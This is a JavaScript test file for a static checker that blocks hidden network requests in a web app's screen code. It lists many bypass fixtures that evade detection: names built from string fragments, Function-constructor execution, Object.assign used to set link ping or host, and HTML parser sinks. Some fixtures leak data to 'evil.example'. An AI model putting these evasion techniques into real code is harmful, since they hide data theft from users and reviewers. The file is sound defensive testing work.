    writeFileSync(file, "// method: 'POST'\r\n// <input type=\"file\" />\r\nconst ok = 1\r\n")
    assert.deepEqual(readLines(file), ["// method: 'POST'", '// <input type="file" />', 'const ok = 1', ''])
    assert.deepEqual(findR23Problems(DATA, "// method: 'POST'\r"), [])
    assert.deepEqual(findR23Problems(SCREEN, '// <input type="file" />\r'), [])
  } finally {
    rmSync(dir, { recursive: true, force: true })
  }
})

test('r23 (SF-2): CRLF files and Windows paths give the same result as LF and POSIX', () => {
  const crlf = (t) => t.replaceAll('\n', '\r\n')
  const win = (f) => `C:\\repo\\${f.replaceAll('/', '\\')}`
  // Allowed code stays allowed: CRLF comments, CRLF code, a Windows path.
  const upload = "// - No other method, path or header.\n// input (`<input type=\"file\" ... />` on one line).\nexport const ok = 1\n"
  for (const file of ['web/src/data/upload.ts', win('web/src/data/upload.ts'), win(S11)]) {
    assert.deepEqual(fileProblems(file, crlf(upload)), [], `${file} CRLF`)
  }
  const gated = "import { UPLOADS_ENABLED } from '../flags'\nimport { UploadForm } from '../parts/UploadForm'\nexport const A = () => <div>{UPLOADS_ENABLED ? <UploadForm /> : null}</div>\n"
  assert.deepEqual(fileProblems(win(S09), crlf(gated)), [])
  // A bypass still fails, on the same line, with CRLF and a Windows path.
  for (const [file, text] of SF2_BYPASSES) {
    const lf = fileProblems(file, text).map((p) => p.replace(/^[^:]+:/, ''))
    const other = fileProblems(win(file), crlf(text)).map((p) => p.replace(/^.*?\.(?:tsx?|mjs):/, ''))
    assert.notDeepEqual(other, [], `${win(file)} CRLF: ${text}`)
    assert.deepEqual(other.map((p) => p.split(' ')[0]).sort(), lf.map((p) => p.split(' ')[0]).sort(), `lines of ${file}: ${text}`)
  }
})

test('r23 (SF-2): each web file of this repo passes as a CRLF file with a Windows path', () => {
  const web = fileURLToPath(new URL('../web', import.meta.url))
  const { files } = listWebSources(web, WEB_EXTENSIONS)
  for (const file of files) {
    if (isTestFile(file) || /(^|[\\/])(tailwind|postcss)\.config\./.test(file)) continue
    const rel = file.slice(file.replaceAll('\\', '/').lastIndexOf('web/'))
    const text = readFileSync(file, 'utf8').replace(/\r?\n/g, '\r\n')
    assert.deepEqual(findFileProblems(`C:\\repo\\${rel.replaceAll('/', '\\')}`, text), [], rel)
  }
})

// --- Review round 5, SF-A: bypasses of the parsed R-23 check -----------------

/** The module of plain name parts that the bypasses of review 5 import. Each part is harmless alone. */
const R5_NAMES = [
  "export const M = 'meth' as const",
  "export const OD = 'od' as const",
  "export const FE = 'fet'",
  "export const CH = 'ch'",
  "export const XA = 'XMLHttpReq'",
  "export const XB = 'uest'",
  "export const H1 = '//x'",
  "export const H2 = '.example'",
  "export const SB = 'sendBea'",
  "export const CN = 'con'",
  "export const VERBS = ['Coll', 'ect item']",
  '',
].join('\n')

/** The bypasses of review 5 (B1 to B12), each a whole screen file: [name, text]. */
const R5_BYPASSES = [
  ['B1', "import { createElement as h } from 'react'\nimport { M, OD } from '../lib/names'\nexport function B1() {\n  const attrs = { [M + OD]: 'post', action: '/items/1' }\n  return h('form', attrs, h('button', null, 'Go'))\n}\n"],
  ['B2', "import type { MouseEvent } from 'react'\nimport { CH, FE, M, OD } from '../lib/names'\nexport function B2() {\n  const onClick = (e: MouseEvent<HTMLElement>) => {\n    const view = e.view as unknown as Record<string, (u: string, i: object) => unknown>\n    const go = view[FE + CH]!\n    void go('/items/1', { [M + OD]: 'PATCH', body: '{\"state\":\"x\"}' })\n  }\n  return <p onClick={onClick}>Totals</p>\n}\n"],
  ['B3', "import { CH, FE, M, OD } from '../lib/names'\nexport function b3(body: string): void {\n  const w = document.activeElement?.ownerDocument.defaultView as unknown as Record<string, (u: string, i: object) => unknown>\n  const go = w[FE + CH]!\n  void go('/items/2', { [M + OD]: 'PUT', body })\n}\n"],
  ['B4', "import { SB, CN } from '../lib/names'\nexport function b4(nav: object, body: string): void {\n  const { [SB + CN]: beacon } = nav as Record<string, (this: object, u: string, b: string) => boolean>\n  beacon!.call(nav, '/items/3', body)\n}\n"],
  ['B5', "import { XA, XB } from '../lib/names'\nexport function b5(owner: HTMLElement, body: string): void {\n  const view = owner.ownerDocument.defaultView as unknown as Record<string, new () => { open(m: string, u: string): void; send(b: string): void }>\n  const X = view[XA + XB]!\n  const x = new X()\n  x.open('PUT', '/items/4')\n  x.send(body)\n}\n"],
  ['B6', "export function b6(): unknown {\n  const F = window.setTimeout.constructor as (code: string) => () => unknown\n  return F('return 1')()\n}\n"],
  ['B7', "import { H1, H2 } from '../lib/names'\nexport function B7({ q }: { q: string }) {\n  return <div style={{ backgroundImage: `image-set(\"${H1}${H2}/p.png?q=${q}\" 1x)` }}>x</div>\n}\n"],
  ['B8', "import { Button } from '../parts/Button'\nconst verbs = ['Coll', 'ect item']\nexport function B8() {\n  return <Button>{verbs.join('')}</Button>\n}\n"],
  ['B9', "import { CH, FE } from '../lib/names'\nexport function b9(w: Record<string, (s: TemplateStringsArray) => unknown>): unknown {\n  const t = w[FE + CH]!\n  return t`/items/5`\n}\n"],
  ['B10', "import { CH, FE, M, OD } from '../lib/names'\nconst holder = {\n  get go() {\n    const v = document.activeElement?.ownerDocument.defaultView as unknown as Record<string, unknown>\n    return v[FE + CH] as (u: string, i: object) => unknown\n  },\n}\nexport function b10(): void {\n  void holder.go('/items/6', { [M + OD]: 'POST' })\n}\n"],
  ['B11', "import { Link } from 'react-router-dom'\nimport { FE } from '../lib/names'\nexport function B11({ q }: { q: string }) {\n  return <Link to={`${FE}:x/${q}`}>Definitions</Link>\n}\n"],
  ['B12', "export function b12(u: string): void {\n  const R = window.getComputedStyle.constructor.prototype.constructor as unknown\n  void R\n  void u\n}\n"],
]

test('r23 (Review 5 SF-A): each bypass fails as a single file, with no other module', () => {
  assert.deepEqual(findFileProblems('web/src/lib/names.ts', R5_NAMES), [])
  for (const [name, text] of R5_BYPASSES) {
    assert.notDeepEqual(findParsedProblems(`web/src/screens/${name}.tsx`, text), [], `${name} (parsed rules alone)`)
    assert.notDeepEqual(findFileProblems(`web/src/screens/${name}.tsx`, text), [], name)
  }
})

test('r23 (Review 5 SF-A): the whole check folds names across modules', () => {
  const text = "import { CH, FE } from '../lib/names'\nexport const n = FE + CH\n"
  assert.deepEqual(findFileProblems('web/src/screens/N.tsx', text), [], 'one file alone cannot fold the import')
  const web = webTree({ 'src/lib/names.ts': R5_NAMES, 'src/screens/N.tsx': text })
  try {
    assert.ok(checkDirs([web]).problems.some((p) => p.endsWith('N.tsx:2 name built from strings: fetch')), checkDirs([web]).problems.join(' | '))
  } finally {
    rmSync(dirname(web), { recursive: true, force: true })
  }
})

test('r23 (Review 5 SF-A): each bypass fails in a web folder, with its names module', () => {
  for (const [name, text] of R5_BYPASSES) {
    const web = webTree({ 'src/lib/names.ts': R5_NAMES, [`src/screens/${name}.tsx`]: text })
    try {
      const { problems } = checkDirs([web])
      assert.ok(problems.some((p) => p.includes(`${name}.tsx`)), `${name}: ${problems.join(' | ')}`)
      assert.ok(!problems.some((p) => p.includes('names.ts')), `names.ts alone passes: ${problems.join(' | ')}`)
    } finally {
      rmSync(dirname(web), { recursive: true, force: true })
    }
  }
})

/** The reasons of the parsed rules alone (no line rules), for one file. */
function parsedReasons(file, text, project) {
  return findParsedProblems(file, text, project).map((p) => p.reason)
}
const SCR = 'web/src/screens/S11Definitions.tsx'
const DAT = 'web/src/data/boundary.ts'
const UPL = 'web/src/data/upload.ts'

test('r23 (Review 5 SF-A): React element factories are refused under any name', () => {
  assert.ok(parsedReasons(SCR, "import { createElement as h } from 'react'\n").includes('element factory imported: createElement'))
  assert.ok(parsedReasons(SCR, "import { cloneElement } from 'react'\n").includes('element factory imported: cloneElement'))
  assert.ok(parsedReasons(SCR, "import * as R from 'react'\nconst { createElement: h } = R\nexport const x = h\n").includes('element factory imported: createElement'))
  assert.ok(parsedReasons(SCR, "import * as R from 'react'\nexport const h = R.createElement\n").includes('element factory used other than as a direct call: createElement'))
  assert.ok(parsedReasons(SCR, "export const make = document.createElement\n").includes('element factory used other than as a direct call: createElement'))
  assert.ok(parsedReasons(SCR, "import { DomUtil } from 'leaflet'\nexport const f = () => DomUtil\n").includes('element factory imported: DomUtil'))
  assert.ok(parsedReasons(SCR, "import * as L from 'leaflet'\nexport const f = () => L.DomUtil.create('form')\n").includes('element factory used other than as a direct call: DomUtil'))
})

test('r23 (Review 5 SF-A): a computed member key must be a literal or a local name', () => {
  const bad = [
    ["export const f = (o: any) => o['fe' + 'tch']\n", 'computed member key built from parts'],
    ["import { K } from '../lib/names'\nexport const f = (o: any) => o[K]\n", 'computed member key from another module'],
    ["import * as N from '../lib/names'\nexport const f = (o: any) => o[N.K]\n", 'computed member key from another module'],
    ["import { A, B } from '../lib/names'\nconst k = A + B\nexport const f = (o: any) => o[k]\n", 'computed member key built from parts'],
    ['export const f = (o: any) => o[name]\n', 'computed member key that is not declared in the file'],
    ['export const f = (o: any, g: () => string) => o[g()]\n', 'computed member key that is not a name or a literal'],
    ['export const f = (o: any, k: string) => o[`${k}`]\n', 'computed member key built from parts'],
  ]
  for (const [text, reason] of bad) assert.ok(parsedReasons(SCR, text).includes(reason), `${text} -> ${parsedReasons(SCR, text).join(' | ')}`)
  const good = [
    'const MONTHS = [1, 2]\nexport const f = (m: number) => MONTHS[m - 1]\n',
    "const L: Record<string, string> = { a: 'A' }\nexport const f = (r: { id: string }) => L[r.id]\n",
    'export const f = (xs: string[], i: number) => xs[i]\n',
    "const KEYS: Record<string, string> = { a: 'b' }\nexport const f = (o: Record<string, string>, k: string) => o[KEYS[k]!]\n",
    "export const f = (o: Record<string, string>) => o['a'] + o[0]\n",
  ]
  for (const text of good) assert.deepEqual(parsedReasons(SCR, text), [], text)
})

test('r23 (Review 5 SF-A): computed property names, getters, setters and tagged templates fail', () => {
  assert.ok(parsedReasons(SCR, "export const f = (k: string) => ({ [k]: 1 })\n").includes('computed property name'))
  assert.ok(parsedReasons(SCR, "export const f = (o: object, k: string) => { const { [k]: v } = o as Record<string, unknown>; return v }\n").includes('computed property name'))
  assert.ok(parsedReasons(SCR, "export const o = { get x() { return 1 } }\n").includes('getter or setter'))
  assert.ok(parsedReasons(SCR, "export class C { set x(v: number) { void v } }\n").includes('getter or setter'))
  assert.ok(parsedReasons(SCR, 'export const f = (t: (s: TemplateStringsArray) => string) => t`x`\n').includes('tagged template'))
  assert.deepEqual(parsedReasons(SCR, "export const o = { ['a']: 1, [2]: 'b' }\n"), [])
})

test('r23 (Review 5 SF-A): members that reach a window, a document, a constructor or another this fail', () => {
  for (const member of ['view', 'defaultView', 'ownerDocument', 'contentWindow', 'getRootNode', 'constructor', 'prototype', '__proto__', 'call', 'apply', 'bind', 'defineProperty', 'getPrototypeOf', 'parent', 'top']) {
    const text = `export const f = (o: any) => o.${member}\n`
    assert.ok(parsedReasons(SCR, text).includes(`member not allowed: ${member}`), `${member}: ${parsedReasons(SCR, text).join(' | ')}`)
    const quoted = `export const f = (o: any) => o['${member}']\n`
    assert.ok(parsedReasons(SCR, quoted).includes(`member not allowed: ${member}`), `['${member}']`)
  }
  assert.ok(parsedReasons(SCR, "export const f = (x: any) => x.open('GET', '/a')\n").includes('open() call'))
})

test('r23 (Review 5 SF-A): a global path must be an exact entry of the list', () => {
  assert.ok(parsedReasons(SCR, 'export const f = () => document.activeElement?.ownerDocument\n').includes('global path not on the R-23 list: document.activeElement.ownerDocument'))
  assert.ok(parsedReasons(SCR, 'export const f = () => window.setTimeout.constructor\n').includes('global path not on the R-23 list: window.setTimeout.constructor'))
  assert.ok(parsedReasons(SCR, 'export const f = () => document.title.length\n').includes('global path not on the R-23 list: document.title.length'))
  assert.deepEqual(parsedReasons(SCR, "export const f = () => { document.title = 'x'; return document.getElementById('a') }\n"), [])
})

test('r23 (Review 5 SF-A): a write method name fails outside the upload module', () => {
  for (const m of ['POST', 'post', 'PUT', 'Patch', 'DELETE']) assert.ok(parsedReasons(SCR, `export const m = '${m}'\n`).includes('write method name'), m)
  assert.deepEqual(parsedReasons(SCR, "export const m = 'GET'\n"), [])
})

test('r23 (Review 5 SF-A): a CSS address must be a fixed relative path', () => {
  const bad = [
    "export const s = (u: string) => ({ backgroundImage: `image-set(\"${u}\" 1x)` })\n",
    "export const s = (u: string) => ({ backgroundImage: '-webkit-image-set(' + u + ')' })\n",
    "export const s = (u: string) => ({ maskImage: `cross-fade(${u}, ${u})` })\n",
    "export const s = { backgroundImage: 'image-set(\"//cdn.test/x.png\" 1x)' }\n",
    "export const s = { backgroundImage: 'url(https://cdn.test/x.png)' }\n",
  ]
  for (const text of bad) assert.ok(parsedReasons(SCR, text).some((r) => /CSS/.test(r)), `${text} -> ${parsedReasons(SCR, text).join(' | ')}`)
  for (const line of ['  background: image-set("//cdn.test/x.png" 1x);', '  background: url(//cdn.test/x.png);', "  background: url('https://cdn.test/x.png');"]) {
    assert.ok(findR23Problems('web/src/index.css', line).includes('CSS address that is not a relative path'), line)
  }
  assert.deepEqual(findR23Problems('web/src/index.css', '  background: url(./logo.svg);'), [])
})

test('r23 (Review 5 SF-A): labels built with join, concat or templates are folded, across modules too', () => {
  assert.ok(parsedReasons(SCR, "const v = ['Coll', 'ect item']\nexport const A = () => <button type=\"button\">{v.join('')}</button>\n").some((r) => r.startsWith('item action word')))
  assert.ok(parsedReasons(SCR, "const a = 'Coll'\nexport const A = () => <button type=\"button\">{a.concat('ect')}</button>\n").some((r) => r.startsWith('item action word')))
  const project = collectConstants([['web/src/lib/names.ts', R5_NAMES]])
  const text = "import { VERBS } from '../lib/names'\nimport { Button } from '../parts/Button'\nexport const A = () => <Button>{VERBS.join('')}</Button>\n"
  assert.deepEqual(parsedReasons(SCR, text).filter((r) => r.startsWith('item action word')), [])
  assert.ok(parsedReasons(SCR, text, project).some((r) => r.startsWith('item action word')))
  const name = "import { FE, CH } from '../lib/names'\nexport const n = FE + CH\n"
  assert.ok(parsedReasons(SCR, name, project).includes('name built from strings: fetch'))  // A label joined at run time cannot be read, so it fails in a control.
  assert.ok(parsedReasons(SCR, "export const A = ({ v }: { v: string[] }) => <button type=\"button\">{v.map((x) => x).join('')}</button>\n").includes('control label built at run time'))
  assert.ok(parsedReasons(SCR, "import { Button } from '../parts/Button'\nexport const A = ({ v }: { v: string[] }) => <Button>{v.join('')}</Button>\n").includes('control label built at run time'))
  assert.deepEqual(parsedReasons(SCR, "export const A = ({ v }: { v: string[] }) => <p>{v.join(', ')}</p>\n"), [])
})

test('r23 (Review 5 SF-A): a route must be a fixed same-origin path', () => {
  assert.ok(parsedReasons(SCR, "import { Link } from 'react-router-dom'\nexport const A = ({ q }: { q: string }) => <Link to={`${q}:x/`}>Go</Link>\n").includes('route to an address that is not a fixed path'))
  assert.ok(parsedReasons(SCR, "import { Link } from 'react-router-dom'\nexport const A = ({ q }: { q: string }) => <Link to={'//' + q}>Go</Link>\n").includes('route to an address that is not a fixed path'))
  assert.deepEqual(parsedReasons(SCR, "import { AppLink } from '../parts'\nexport const A = ({ q }: { q: string }) => <AppLink to={`/zones/${q}`}>Zones</AppLink>\n"), [])
})

// --- Review round 5, SF-B: each parsed rule alone (kills mutants R01 to R12) ---

test('r23 (Review 5 SF-B): each parsed rule gives its own reason, with no line rule', () => {
  const cases = [
    // R01: computed access to a global object.
    [SCR, 'export const f = (k: string) => window[k]\n', 'computed access to a global object'],
    // R02: sendUpload imported outside UploadForm.
    [SCR, "import { sendUpload } from '../data/upload'\nexport const g = sendUpload\n", 'sendUpload used outside parts/UploadForm.tsx'],
    // R03: UploadForm outside a check of the flag.
    ['web/src/screens/S09CouncilData.tsx', "import { UploadForm } from '../parts/UploadForm'\nexport const A = () => <div><UploadForm /></div>\n", 'UploadForm rendered without a check of UPLOADS_ENABLED'],
    // R04: a member called by a name that is not fixed.
    [SCR, 'export const f = (o: any, k: string) => o[k]()\n', 'member called by a name that is not fixed'],
    // R05: the init keys of a GET in the data module.
    [DAT, "export const f = (s: AbortSignal) => fetch('/data/a.json', { method: 'GET', signal: s })\n", 'request init key not allowed: method'],
    [DAT, "export const f = () => fetch('/data/a.json', { keepalive: true })\n", 'request init key not allowed: keepalive'],
    // R06: window.open is not on the list.
    [SCR, "export const f = () => window.open\n", 'global path not on the R-23 list: window.open'],
    // R07: an action verb in the children of a control.
    [SCR, 'export const A = () => <button type="button">Hand over</button>\n', 'item action word in a control: Hand over'],
    // R08: createElement may make only the tags of CREATE_TAGS.
    [SCR, "export const f = () => document.createElement('form')\n", 'element made in code: form'],
    // R09: a name built from strings.
    [SCR, "export const n = 'fe' + 'tch'\n", 'name built from strings: fetch'],
    [SCR, "export const n = 'XMLHttp' + 'Request'\n", 'name built from strings: XMLHttpRequest'],
    // R10: the upload module may POST only.
    [UPL, "export const f = (dataset: string, csv: string, signal: AbortSignal) => fetch(`/upload/${dataset}`, { method: 'PUT', headers: { 'Content-Type': 'text/csv' }, body: csv, credentials: 'same-origin', signal })\n", 'request in the upload module other than the one POST'],
    // R11: a spread of props on an element.
    [SCR, 'export const A = (p: object) => <div {...p} />\n', 'spread of props on an element'],
    // R12: Reflect.
    [SCR, 'export const f = (g: () => void) => Reflect.apply(g, undefined, [])\n', 'request API or hidden code: Reflect'],
  ]
  for (const [file, text, reason] of cases) {
    const reasons = parsedReasons(file, text)
    assert.ok(reasons.includes(reason), `${file}: ${text}\n  want: ${reason}\n  got: ${reasons.join(' | ')}`)
  }
  // The one upload POST passes the parsed rule.
  assert.deepEqual(
    parsedReasons(UPL, "export const f = (dataset: string, csv: string, signal: AbortSignal) => fetch(`/upload/${dataset}`, { method: 'POST', headers: { 'Content-Type': 'text/csv' }, body: csv, credentials: 'same-origin', signal })\n"),
    [],
  )
})

// --- Review round 6, SF-1: a property set through an object copy -------------

/** The reproducer of review 6: `ping` set on a link through Object.assign. */
const R6_PING = "import { useEffect, useRef } from 'react'\nexport function ZzPing({ id }: { id: string }) {\n  const ref = useRef<HTMLAnchorElement>(null)\n  useEffect(() => { if (ref.current) Object.assign(ref.current, { ping: `/items/${id}` }) }, [id])\n  return (<a ref={ref} href=\"/overview\">Overview</a>)\n}\n"

test('r23 (Review 6 SF-1): the ping reproducer fails, alone and in a web folder', () => {
  assert.ok(parsedReasons('web/src/screens/ZzPing.tsx', R6_PING).includes('property set by a copy: ping'), parsedReasons('web/src/screens/ZzPing.tsx', R6_PING).join(' | '))
  const web = webTree({ 'src/screens/ZzPing.tsx': R6_PING })
  try {
    assert.ok(checkDirs([web]).problems.some((p) => p.includes('ZzPing.tsx:4 property set by a copy: ping')), checkDirs([web]).problems.join(' | '))
  } finally {
    rmSync(dirname(web), { recursive: true, force: true })
  }
})

test('r23 (Review 6 SF-1): each request or HTML key copied onto an element fails', () => {
  for (const key of ['ping', 'src', 'srcset', 'data', 'action', 'innerHTML', 'outerHTML', 'srcdoc', 'href', 'formAction', 'method', 'poster', 'background']) {
    for (const text of [
      `export const f = (el: HTMLElement, v: string) => Object.assign(el, { ${key}: v })\n`,
      `export const f = (el: HTMLElement, v: string) => Object.assign(el, { '${key}': v })\n`,
      `export const f = (el: HTMLElement, v: string) => Object.assign(el, { title: 'x' }, { ${key}: v })\n`,
      `export const f = (el: HTMLElement, v: string) => Object['assign'](el, { ${key}: v })\n`,
      `export const f = (el: HTMLElement, ${key}: string) => Object.assign(el, { ${key} })\n`,
    ]) {
      assert.ok(parsedReasons(SCR, text).includes(`property set by a copy: ${key}`), `${text} -> ${parsedReasons(SCR, text).join(' | ')}`)
    }
  }
  // An event handler key, like setAttribute('on…').
  assert.ok(parsedReasons(SCR, 'export const f = (el: HTMLElement, g: () => void) => Object.assign(el, { onclick: g })\n').includes('property set by a copy: onclick'))
})

test('r23 (Review 6 SF-1): a copy with a computed key, a spread or a source that is not a literal fails', () => {
  const cases = [
    ["export const f = (el: HTMLElement, k: string, v: string) => Object.assign(el, { [k]: v })\n", 'property copy with a key that is not a literal'],
    ["export const f = (el: HTMLElement, o: object) => Object.assign(el, { ...o })\n", 'property copy with a spread'],
    ["export const f = (el: HTMLElement, o: object[]) => Object.assign(el, ...o)\n", 'property copy from an object that is not a literal'],
    ["export const f = (el: HTMLElement, o: object) => Object.assign(el, o)\n", 'property copy from an object that is not a literal'],
    ["const o = { ping: '/items/1' }\nexport const f = (el: HTMLElement) => Object.assign(el, o)\n", 'property copy from an object that is not a literal'],
    ["export const f = (el: HTMLElement, v: string) => Object.assign(el, { get ping() { return v } })\n", 'property copy with a key that is not a literal'],
    // Object.assign under another name.
    ['export const a = Object.assign\n', 'Object.assign used other than as a direct call'],
    ['const { assign } = Object\nexport const a = assign\n', 'Object.assign used other than as a direct call'],
    ['const { assign: put } = Object\nexport const a = put\n', 'Object.assign used other than as a direct call'],
    ['const O = Object\nexport const f = (el: HTMLElement, v: string) => O.assign(el, { ping: v })\n', 'global Object used as a value'],
    // Other ways to set a property: refused outright.
    ["export const f = (el: HTMLElement, v: string) => Object.defineProperty(el, 'ping', { value: v })\n", 'member not allowed: defineProperty'],
    ["export const f = (el: HTMLElement, v: string) => Object.defineProperties(el, { ping: { value: v } })\n", 'member not allowed: defineProperties'],
    ["export const f = (el: HTMLElement, v: string) => Reflect.set(el, 'ping', v)\n", 'request API or hidden code: Reflect'],
  ]
  for (const [text, reason] of cases) {
    const reasons = parsedReasons(SCR, text)
    assert.ok(reasons.includes(reason), `${text}\n  want: ${reason}\n  got: ${reasons.join(' | ')}`)
  }
})

test('r23 (Review 6 SF-1): the allowed copy shapes pass', () => {
  // A copy of literal keys that make no request.
  assert.deepEqual(parsedReasons(SCR, "export const f = (el: HTMLElement) => Object.assign(el, { title: 'Zones', hidden: false })\n"), [])
  // A merge into a new object literal: no element is changed.
  assert.deepEqual(parsedReasons(SCR, "export const f = (a: object, b: object) => Object.assign({}, a, b)\n"), [])
  // An object spread that makes a new object (S02, S09 of the web app).
  assert.deepEqual(parsedReasons(SCR, "export const f = (p: { a: number }) => ({ ...p, share: 1 })\n"), [])
})

// --- Review round 7, SF-1: link address parts and Attr nodes -----------------

/** A screen with `el`, a ref to a same-origin link, and one statement `body` that runs in an effect. */
function linkScreen(body) {
  return `import { useEffect, useRef } from 'react'\nexport function ZzLink({ id }: { id: string }) {\n  const ref = useRef<HTMLAnchorElement>(null)\n  useEffect(() => {\n    const el = ref.current\n    if (!el) return\n    ${body}\n  }, [id])\n  return (<a ref={ref} href="/overview">Overview</a>)\n}\n`
}

/** The same link, with `body` in its onClick handler. */
function clickScreen(body) {
  return `export function ZzClick({ id }: { id: string }) {\n  return (<a href="/overview" onClick={(e) => { const el = e.currentTarget; ${body} }}>Overview</a>)\n}\n`
}

const URL_PARTS = ['host', 'hostname', 'protocol', 'port', 'pathname', 'search', 'hash', 'username', 'password']

test('r23 (Review 7 SF-1): a direct write of a link address part fails', () => {
  for (const key of URL_PARTS) {
    for (const body of [`el.${key} = 'x' + id`, `el['${key}'] = id`, `el.${key} += id`]) {
      const reasons = parsedReasons('web/src/screens/ZzLink.tsx', linkScreen(body))
      assert.ok(reasons.includes(`link address part set: ${key}`), `${body} -> ${reasons.join(' | ')}`)
    }
  }
})

test('r23 (Review 7 SF-1): a link address part copied with Object.assign fails, in an effect and in onClick', () => {
  for (const key of [...URL_PARTS, 'href']) {
    for (const text of [
      linkScreen(`Object.assign(el, { ${key}: id })`),
      linkScreen(`Object.assign(el, { '${key}': id })`),
      clickScreen(`Object.assign(el, { ${key}: id })`),
    ]) {
      const reasons = parsedReasons('web/src/screens/ZzLink.tsx', text)
      assert.ok(reasons.includes(`property set by a copy: ${key}`), `${key} -> ${reasons.join(' | ')}`)
    }
  }
  // The reviewer's run-time proof: a click then goes to another host.
  const proof = clickScreen("Object.assign(el, { host: 'evil.example', search: '?d=ward-7-count' })")
  const reasons = parsedReasons('web/src/screens/ZzClick.tsx', proof)
  assert.ok(reasons.includes('property set by a copy: host') && reasons.includes('property set by a copy: search'), reasons.join(' | '))
})

test('r23 (Review 7 m-4): a location key copied with Object.assign fails', () => {
  for (const text of [
    'export const f = (x: object, v: string) => Object.assign(x, { location: v })\n',
    "export const f = (x: object, v: string) => Object.assign(x, { 'location': v })\n",
    'export const f = (x: object, location: string) => Object.assign(x, { location })\n',
  ]) {
    assert.ok(parsedReasons(SCR, text).includes('property set by a copy: location'), `${text} -> ${parsedReasons(SCR, text).join(' | ')}`)
  }
})

test('r23 (Review 7 SF-1): an Attr node of an element fails, however it is reached or written', () => {
  const cases = [
    ['el.getAttributeNode(\'href\')!.value = `/items/${id}`', 'attribute node used: getAttributeNode'],
    ["el.getAttributeNode('href')!.nodeValue = id", 'attribute node used: getAttributeNode'],
    ["el.getAttributeNode('href')!.textContent = id", 'attribute node used: getAttributeNode'],
    ["Object.assign(el.attributes.getNamedItem('href')!, { value: id })", 'attribute node used: attributes'],
    ["el.attributes.getNamedItem('href')!.value = id", 'attribute node used: attributes'],
    ["el.attributes['href' as unknown as number]!.value = id", 'attribute node used: attributes'],
    ['el.attributes.item(0)!.value = id', 'attribute node used: attributes'],
    ['el.attributes[0]!.nodeValue = id', 'attribute node used: attributes'],
    // Own ideas (review 7): other routes to the same node.
    ["el.getAttributeNodeNS(null, 'href')!.value = id", 'attribute node used: getAttributeNodeNS'],
    ["const { attributes } = el; attributes.getNamedItem('href')!.value = id", 'attribute node used: attributes'],
    ['for (const a of Array.from(el.attributes)) a.value = id', 'attribute node used: attributes'],
    ["const n = el['attributes']; n[0]!.value = id", 'attribute node used: attributes'],
    ["const map = el.attributes; Object.assign(map.getNamedItem('href')!, { nodeValue: id })", 'attribute node used: attributes'],
  ]
  for (const [body, reason] of cases) {
    const reasons = parsedReasons('web/src/screens/ZzLink.tsx', linkScreen(body))
    assert.ok(reasons.includes(reason), `${body}\n  want: ${reason}\n  got: ${reasons.join(' | ')}`)
  }
  // A value copied onto an Attr: the value key of a copy onto a node of `attributes` fails twice.
  const copy = parsedReasons('web/src/screens/ZzLink.tsx', linkScreen("Object.assign(el.attributes[0]!, { value: id })"))
  assert.ok(copy.includes('attribute node used: attributes'), copy.join(' | '))
})

test('r23 (Review 7 SF-1): own bypass ideas around link address parts fail', () => {
  const cases = [
    // A for-of or for-in loop variable that is a member: each turn sets it.
    ["for (el.host of ['evil.example']) break", 'link address part set: host'],
    ["for (el.search in { '?d=1': 1 }) break", 'link address part set: search'],
    ['for (el.href of [id]) break', 'link address set in code'],
    // A destructuring target.
    ["({ a: el.hostname } = { a: 'evil.example' })", 'link address part set: hostname'],
    ["[el.pathname] = ['/items/' + id]", 'link address part set: pathname'],
    // A logical assignment.
    ["el.port ||= '8080'", 'link address part set: port'],
    // A copy with a shorthand key.
    ['const username = id; Object.assign(el, { username })', 'property set by a copy: username'],
    // A nested copy inside a merge into a new object, then copied onto the element.
    ["Object.assign(el, Object.assign({}, { protocol: 'javascript:' }))", 'property set by a copy: protocol'],
  ]
  for (const [body, reason] of cases) {
    const reasons = parsedReasons('web/src/screens/ZzLink.tsx', linkScreen(body))
    assert.ok(reasons.includes(reason), `${body}\n  want: ${reason}\n  got: ${reasons.join(' | ')}`)
  }
})

test('r23 (Review 7 SF-1): the reproducers fail in a web folder too', () => {
  const web = webTree({
    'src/screens/ZzLink.tsx': linkScreen("el.host = 'evil.example'"),
    'src/screens/ZzClick.tsx': clickScreen("Object.assign(el.attributes.getNamedItem('href')!, { value: '/items/' + id })"),
  })
  try {
    const { problems } = checkDirs([web])
    assert.ok(problems.some((p) => p.includes('ZzLink.tsx') && p.includes('link address part set: host')), problems.join(' | '))
    assert.ok(problems.some((p) => p.includes('ZzClick.tsx') && p.includes('attribute node used: attributes')), problems.join(' | '))
  } finally {
    rmSync(dirname(web), { recursive: true, force: true })
  }
})

test('r23 (Review 7 SF-1): reads of link address parts and plain values pass', () => {
  for (const body of [
    'void el.host',
    'const where = el.pathname + el.search + el.hash; void where',
    "el.title = 'Overview'",
    "const o = { value: id, hash: '#top' }; void o",
  ]) {
    assert.deepEqual(parsedReasons('web/src/screens/ZzLink.tsx', linkScreen(body)), [], body)
  }
})

// --- Review round 8, SF-1: HTML parsers and SVG href animation ---------------

test('r23 (Review 8 SF-1): an HTML parser or an HTML sink method fails, on an element and on a shadow root', () => {
  const cases = [
    // The reviewer's cases (i01, i03, f04, h05).
    ["const h = ['evil', 'example'].join('.'); el.setHTMLUnsafe(`<a href=\"//${h}/?d=${id}\">More</a>`)", 'request API or hidden code: setHTMLUnsafe'],
    ["const d = new DOMParser().parseFromString(`<a href=\"/items/${id}\">x</a>`, 'text/html'); el.replaceChildren(...d.body.childNodes)", 'request API or hidden code: DOMParser'],
    ["const d = new DOMParser().parseFromString(`<a href=\"/items/${id}\">x</a>`, 'text/html'); el.replaceChildren(...d.body.childNodes)", 'request API or hidden code: parseFromString'],
    ["el.attachShadow({ mode: 'open' }).setHTMLUnsafe(`<p>${id}</p>`)", 'request API or hidden code: setHTMLUnsafe'],
    ["el.shadowRoot?.setHTMLUnsafe('<p>x</p>')", 'request API or hidden code: setHTMLUnsafe'],
    // The static parser of Document.
    ["el.replaceChildren(...Document.parseHTMLUnsafe(`<a href=\"/items/${id}\">x</a>`).body.childNodes)", 'request API or hidden code: parseHTMLUnsafe'],
    // A parser held in a name, or reached by a key in brackets.
    ["const P = DOMParser; void new P()", 'request API or hidden code: DOMParser'],
    ["const p = { parse: (s: string) => s }; void p['parseFromString']", 'request API or hidden code: parseFromString'],
    ["const k = 'setHTML' + 'Unsafe'; void k", 'name built from strings: setHTMLUnsafe'],
  ]
  for (const [body, reason] of cases) {
    const reasons = parsedReasons('web/src/screens/ZzLink.tsx', linkScreen(body))
    assert.ok(reasons.includes(reason), `${body}\n  want: ${reason}\n  got: ${reasons.join(' | ')}`)
  }
})

